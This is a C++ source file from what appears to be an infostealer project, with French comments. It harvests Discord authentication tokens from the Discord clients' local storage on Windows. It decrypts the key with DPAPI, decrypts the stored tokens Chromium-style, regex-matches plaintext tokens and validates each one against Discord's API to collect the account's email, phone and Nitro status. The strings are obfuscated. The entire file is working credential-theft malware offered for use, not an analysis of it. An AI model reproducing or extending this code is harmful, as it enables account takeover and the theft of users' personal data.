// stealer/discord_token.cpp
#include "discord_token.hpp"
#include "../util/crypto.hpp"
#include "../util/xstr.hpp"
#include "../util/paths.hpp"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <regex>
#include <set>
#include <curl/curl.h>
#include <nlohmann/json.hpp>
#include <sstream>

using json = nlohmann::json;
namespace fs = std::filesystem;

namespace stealer {

// ── Paths Discord ─────────────────────────────────────────────────────────────
static const std::vector<std::pair<std::string,std::string>> DC_PATHS = {
    {"Discord",        "discord\\Local Storage\\leveldb"},
    {"Discord Canary", "discordcanary\\Local Storage\\leveldb"},
    {"Discord PTB",    "discordptb\\Local Storage\\leveldb"},
    // Discord dans %LOCALAPPDATA% (installation MSI récente)
    {"Discord_Local",  "..\\Local\\discord\\Local Storage\\leveldb"},
};

// ── b64_decode — même fix que browser.cpp ────────────────────────────────────
static int b64_idx(unsigned char c) {
    static const char T[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const char* p = strchr(T, c);
    return p ? static_cast<int>(p - T) : -1;
}

static std::vector<uint8_t> b64_decode(const std::string& in) {
    std::vector<uint8_t> out;
    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (c == '=') break;
        int pos = b64_idx(c);
        if (pos < 0) continue;
        val = (val << 6) + pos; valb += 6;
        if (valb >= 0) { out.push_back((val >> valb) & 0xFF); valb -= 8; }
    }
    return out;
}

// ── Master key Discord (même mécanique que Chrome) ───────────────────────────
static std::vector<uint8_t> get_dc_key(const std::string& rel) {
    fs::path ls = fs::path(util::appdata()) / rel / ".." / "Local State";
    ls = ls.lexically_normal();
    std::error_code ec;
    if (!fs::exists(ls, ec)) return {};
    std::ifstream f(ls);
    if (!f) return {};
    std::string c((std::istreambuf_iterator<char>(f)),
                   std::istreambuf_iterator<char>());
    auto j = json::parse(c, nullptr, false);
    if (j.is_discarded()) return {};
    auto it = j.find(XS("os_crypt"));
    if (it == j.end()) return {};
    auto it2 = it->find(XS("encrypted_key"));
    if (it2 == it->end()) return {};
    auto raw = b64_decode(it2->get<std::string>());
    if (raw.size() < 5) return {};
    std::vector<uint8_t> enc(raw.begin() + 5, raw.end());
    return cr::decrypt_dpapi(enc);
}

// ── curl write callback ───────────────────────────────────────────────────────
static size_t wcb(char* p, size_t s, size_t n, std::string* str) {
    str->append(p, s * n);
    return s * n;
}

// ── Validation token via API Discord ─────────────────────────────────────────
// ORIGINAL : User-Agent trop court "Mozilla/5.0" -> Discord peut rejeter
static json validate_token(const std::string& token) {
    CURL* curl = curl_easy_init();
    if (!curl) return {};

    std::string resp;
    struct curl_slist* h = nullptr;
    std::string auth = XS("Authorization: ") + token;
    h = curl_slist_append(h, auth.c_str());
    h = curl_slist_append(h, XS("Content-Type: application/json"));
    h = curl_slist_append(h,
        XS("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
           "AppleWebKit/537.36 (KHTML, like Gecko) "
           "Chrome/120.0.0.0 Safari/537.36"));
    h = curl_slist_append(h, XS("X-Super-Properties: eyJvcyI6IldpbmRvd3MifQ=="));

    curl_easy_setopt(curl, CURLOPT_URL,
                     XS("https://discord.com/api/v9/users/@me"));
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER,    h);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, wcb);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA,     &resp);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT,        10L);

    CURLcode rc = curl_easy_perform(curl);
    curl_slist_free_all(h);
    curl_easy_cleanup(curl);

    if (rc != CURLE_OK || resp.empty()) return {};
    return json::parse(resp, nullptr, false);
}

// ── Remplissage DiscordToken depuis JSON ──────────────────────────────────────
static DiscordToken make_token(const std::string& client,
                                const std::string& token,
                                const json& info) {
    DiscordToken dt;
    dt.client_name = client;
    dt.token       = token;
    dt.user_id     = info.value(XS("id"), std::string{});
    // Discord a supprimé discriminator pour les nouveaux comptes -> handle username#0
    std::string uname = info.value(XS("username"), std::string{});
    std::string disc  = info.value(XS("discriminator"), std::string{"0"});
    dt.username = disc == "0" ? uname : uname + "#" + disc;
    dt.email      = info.value(XS("email"),        std::string{});
    dt.phone      = info.value(XS("phone"),        std::string{});
    dt.has_nitro  = info.contains(XS("premium_type")) &&
                    !info[XS("premium_type")].is_null();
    dt.nitro_type = info.value(XS("premium_type"), 0);
    return dt;
}

// ── Main ─────────────────────────────────────────────────────────────────────
std::vector<DiscordToken> steal_discord_tokens() {
    std::vector<DiscordToken> res;
    std::string roaming = util::appdata();

    // Regex token chiffré (préfixe dQw4w9WgXcQ:)
    static const std::regex enc_re(
        R"(dQw4w9WgXcQ:[A-Za-z0-9+/=]+)",
        std::regex::optimize);
    // Regex token legacy (non chiffré)
    static const std::regex leg_re(
        R"(([\w-]{24}\.[\w-]{6}\.[\w-]{27,28}|mfa\.[\w-]{84}))",
        std::regex::optimize);

    // Set global pour éviter les doublons cross-clients
    std::set<std::string> seen_global;

    for (auto& [name, rel] : DC_PATHS) {
        fs::path dir = fs::path(roaming) / rel;
        std::error_code ec;
        if (!fs::exists(dir, ec)) continue;

        auto key = get_dc_key(rel);
        std::set<std::string> seen_local;

        for (auto& entry : fs::directory_iterator(dir, ec)) {
            auto ext = entry.path().extension().string();
            if (ext != ".ldb" && ext != ".log") continue;

            std::ifstream f(entry.path(), std::ios::binary);
            if (!f) continue;
            std::string content((std::istreambuf_iterator<char>(f)),
                                 std::istreambuf_iterator<char>());
            if (content.empty()) continue;

            // ── Tokens chiffrés ───────────────────────────────────────────────
            if (!key.empty()) {
                std::sregex_iterator it(content.begin(),
                                        content.end(), enc_re), end;
                for (; it != end; ++it) {
                    std::string match = it->str();
                    std::string b64   = match.substr(match.find(':') + 1);
                    auto raw = b64_decode(b64);
                    if (raw.empty()) continue;

                    std::string token = cr::decrypt_chromium_value(key, raw);
                    if (token.empty()) continue;
                    if (seen_local.count(token) || seen_global.count(token)) continue;
                    seen_local.insert(token);
                    seen_global.insert(token);

                    auto info = validate_token(token);
                    if (info.is_discarded() || !info.contains(XS("id"))) continue;
                    res.push_back(make_token(name, token, info));
                }
            }

            // ── Tokens legacy (non chiffrés) ──────────────────────────────────
            {
                std::sregex_iterator it(content.begin(),
                                        content.end(), leg_re), end;
                for (; it != end; ++it) {
                    std::string token = it->str();
                    if (seen_local.count(token) || seen_global.count(token)) continue;
                    seen_local.insert(token);
                    seen_global.insert(token);

                    auto info = validate_token(token);
                    if (info.is_discarded() || !info.contains(XS("id"))) continue;
                    res.push_back(make_token(name, token, info));
                }
            }
        }
    }
    return res;
}

// ── Format ────────────────────────────────────────────────────────────────────
std::string format_discord_tokens(const std::vector<DiscordToken>& tokens) {
    std::ostringstream ss;
    ss << XS("=== Discord Tokens (") << tokens.size() << XS(") ===\n");
    for (auto& t : tokens) {
        ss << XS("Client:  ") << t.client_name << "\n"
           << XS("Token:   ") << t.token       << "\n"
           << XS("User:    ") << t.username
                               << XS(" (ID: ") << t.user_id << XS(")\n")
           << XS("Email:   ") << t.email        << "\n"
           << XS("Phone:   ") << t.phone        << "\n"
           << XS("Nitro:   ")
           << (t.has_nitro
               ? (t.nitro_type == 2 ? XS("Nitro") : XS("Nitro Basic"))
               : XS("No"))
           << "\n\n";
    }
    return ss.str();
}

} // namespace stealer